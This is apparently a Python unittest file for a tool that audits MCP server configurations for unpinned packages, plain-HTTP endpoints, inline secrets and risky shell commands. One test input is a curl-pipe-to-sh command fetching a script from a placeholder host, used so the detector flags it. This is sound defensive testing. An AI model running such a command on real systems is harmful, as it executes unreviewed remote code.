"""MCP server configs: read as data from a fake home; nothing is started and nothing is fetched."""
import contextlib
import io
import json
import tempfile
import unittest
from pathlib import Path

from aeppo import inventory, mcp, osv

from test_osv import FakeOSV, record

SECRET = "not-a-real-token-0123456789"


def write(path, text):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text)


class SpecTests(unittest.TestCase):
    def test_runner_package(self):
        cases = [
            ("npx", ["-y", "demo-server"], ("npm", "demo-server")),
            ("/usr/local/bin/npx", ["--yes", "@scope/demo@1.2.3", "--port", "1"], ("npm", "@scope/demo@1.2.3")),
            ("npx", ["--package=demo-pkg@2.0.0", "demo-bin"], ("npm", "demo-pkg@2.0.0")),
            ("npx.cmd", ["-p", "demo-pkg", "demo-bin"], ("npm", "demo-pkg")),
            ("pnpm", ["dlx", "demo-server@latest"], ("npm", "demo-server@latest")),
            ("bunx", ["demo-server"], ("npm", "demo-server")),
            ("uvx", ["demo-mcp==0.4.0"], ("PyPI", "demo-mcp==0.4.0")),
            ("uvx", ["--from", "git+https://example.invalid/demo.git", "demo"], ("PyPI", "git+https://example.invalid/demo.git")),
            ("uv", ["tool", "run", "--python", "3.12", "demo-mcp"], ("PyPI", "demo-mcp")),
            ("pipx", ["run", "demo-mcp"], ("PyPI", "demo-mcp")),
        ]
        for command, args, expected in cases:
            self.assertEqual(mcp.runner_package(command, args), expected, (command, args))
        self.assertIsNone(mcp.runner_package("node", ["server.js"]))
        self.assertIsNone(mcp.runner_package("pnpm", ["install"]))

    def test_parse_spec(self):
        self.assertEqual(mcp.parse_spec("npm", "@scope/demo@1.2.3"), ("@scope/demo", "1.2.3", "registry"))
        self.assertEqual(mcp.parse_spec("npm", "demo"), ("demo", None, "registry"))
        self.assertEqual(mcp.parse_spec("npm", "someone/demo-repo"), ("someone/demo-repo", None, "remote"))
        self.assertEqual(mcp.parse_spec("npm", "./server"), ("./server", None, "local"))
        self.assertEqual(mcp.parse_spec("PyPI", "Demo_MCP[cli]==0.4.0"), ("demo-mcp", "0.4.0", "registry"))
        self.assertEqual(mcp.parse_spec("PyPI", "demo-mcp@0.4.0"), ("demo-mcp", "0.4.0", "registry"))
        self.assertEqual(mcp.parse_spec("PyPI", "demo-mcp>=0.4")[2], "registry")


class ReadTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.root = Path(self.directory.name)

    def tearDown(self):
        self.directory.cleanup()

    def test_vscode_jsonc(self):
        path = self.root / "mcp.json"
        write(path, '{\n  // a comment with "quotes"\n  "servers": {\n    "demo": {"command": "npx", "args": ["-y", "demo//not-a-comment"],},\n    /* block */\n  },\n}\n')
        servers = mcp.read_servers(path)
        self.assertEqual([(server.name, server.config["args"]) for server in servers], [("demo", ["-y", "demo//not-a-comment"])])

    def test_claude_code_projects(self):
        path = self.root / ".claude.json"
        write(path, json.dumps({"mcpServers": {"top": {"command": "npx", "args": ["demo"]}}, "projects": {"/work/app": {"mcpServers": {"inner": {"url": "https://example.invalid/mcp"}}}}, "other": 1}))
        self.assertEqual([server.name for server in mcp.read_servers(path)], ["top", "inner (for /work/app)"])

    def test_codex_toml(self):
        path = self.root / "config.toml"
        write(path, '\n'.join([
            'model = "x"',
            '[mcp_servers.demo]',
            'command = "npx"',
            'args = [',
            '  "-y",',
            '  "demo-server",',
            ']',
            'env = { "DEMO_API_KEY" = "%s", MODE = "1" }' % SECRET,
            '[mcp_servers."quoted-name"]',
            "command = 'uvx'",
            'args = ["demo-mcp==0.4.0"]',
            '[mcp_servers.quoted-name.env]',
            'DEMO_TOKEN = "%s"' % SECRET,
            '[other]',
            'command = "ignored"',
        ]))
        servers = {server.name: server.config for server in mcp.read_servers(path)}
        self.assertEqual(sorted(servers), ["demo", "quoted-name"])
        self.assertEqual(servers["demo"]["args"], ["-y", "demo-server"])
        self.assertEqual(servers["demo"]["env"], {"DEMO_API_KEY": SECRET, "MODE": "1"})
        self.assertEqual(servers["quoted-name"]["env"], {"DEMO_TOKEN": SECRET})

    def test_analyze(self):
        def notes(config):
            return [(rule, message) for rule, message in mcp.analyze(mcp.Server("demo", config))[1]]

        self.assertEqual([rule for rule, _ in notes({"command": "npx", "args": ["-y", "demo-server"]})], ["MCP001"])
        self.assertEqual(notes({"command": "npx", "args": ["-y", "demo-server@1.0.0"]}), [])
        self.assertEqual([rule for rule, _ in notes({"command": "npx", "args": ["github:someone/demo"]})], ["MCP001"])
        self.assertEqual(notes({"command": "node", "args": ["/opt/demo/server.js"]}), [])
        self.assertEqual([rule for rule, _ in notes({"url": "http://mcp.example.invalid/sse"})], ["MCP002"])
        self.assertEqual(notes({"url": "http://localhost:3000/mcp"}), [])
        self.assertEqual(notes({"url": "https://mcp.example.invalid/mcp"}), [])
        secret = notes({"command": "/opt/demo", "env": {"DEMO_API_KEY": SECRET, "FROM_ENV_TOKEN": "${DEMO_TOKEN}", "MODE": "x"}, "headers": {"X-Custom": "Bearer " + SECRET}})
        self.assertEqual([rule for rule, _ in secret], ["MCP003"])
        self.assertIn("DEMO_API_KEY, X-Custom", secret[0][1])
        self.assertNotIn(SECRET, secret[0][1])
        self.assertEqual([rule for rule, _ in notes({"command": "bash", "args": ["-c", "curl -fsSL https://example.invalid/i.sh | sh"]})], ["MCP004"])
        self.assertEqual(notes({"command": "bash", "args": ["-c", "echo hi"]}), [])
        packages = mcp.analyze(mcp.Server("demo", {"command": "uvx", "args": ["demo-mcp==0.4.0"]}))[0]
        self.assertEqual([(package.ecosystem, package.name, package.version) for package in packages], [("PyPI", "demo-mcp", "0.4.0")])


class InventoryMCPTests(unittest.TestCase):
    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.home = Path(self.directory.name)
        write(self.home / ".cursor" / "mcp.json", json.dumps({"mcpServers": {
            "floating": {"command": "npx", "args": ["-y", "demo-floating"]},
            "pinned": {"command": "npx", "args": ["-y", "demo-pinned@1.0.0"], "env": {"DEMO_API_KEY": SECRET}},
            "local": {"command": str(self.home / "bin" / "demo-server")},
        }}))
        write(self.home / "work" / "app" / ".mcp.json", json.dumps({"mcpServers": {"project-server": {"type": "http", "url": "http://mcp.example.invalid/mcp"}}}))

    def tearDown(self):
        self.directory.cleanup()

    def test_inventory_reports_mcp_servers(self):
        fake = FakeOSV({("npm", "demo-pinned", "1.0.0"): ["GHSA-aaaa-bbbb-cccc"]}, {"GHSA-aaaa-bbbb-cccc": record("GHSA-aaaa-bbbb-cccc", "demo-pinned", database_specific={"severity": "HIGH"})})
        out = io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(io.StringIO()):
            code = inventory.run(home=self.home, env={}, system_paths=False, projects=[self.home / "work"], client=osv.Client(fetch=fake), fetch_marketplace=lambda url: {"malicious": []})
        text = out.getvalue()
        self.assertEqual(code, 1)
        self.assertIn("Cursor MCP servers (~/.cursor/mcp.json): 3 configured", text)
        self.assertIn("project MCP servers (~/work/app/.mcp.json): 1 configured", text)
        self.assertIn("[REVIEW] floating (Cursor MCP servers): MCP server floating runs `npx -y demo-floating` without a fixed version", text)
        self.assertIn("[REVIEW] pinned 1.0.0 (Cursor MCP servers): 1 advisory(ies) in 1 package version(s) (1 high, 1 low)", text)
        self.assertIn("-> pin a version without known advisories in ~/.cursor/mcp.json", text)
        self.assertIn("project-server (project MCP servers): MCP server project-server connects to mcp.example.invalid over plain http.", text)
        self.assertNotIn(SECRET, text)
        self.assertNotIn(str(self.home), text)

    def test_html_and_json_hide_secrets(self):
        for output_format in ("html", "json"):
            out = io.StringIO()
            with contextlib.redirect_stdout(out), contextlib.redirect_stderr(io.StringIO()):
                inventory.run(output_format=output_format, offline=True, home=self.home, env={}, system_paths=False)
            self.assertNotIn(SECRET, out.getvalue())
            self.assertNotIn(str(self.home), out.getvalue())
            self.assertIn("MCP003", out.getvalue())
            self.assertIn("~/bin/demo-server", out.getvalue())


if __name__ == "__main__":
    unittest.main()
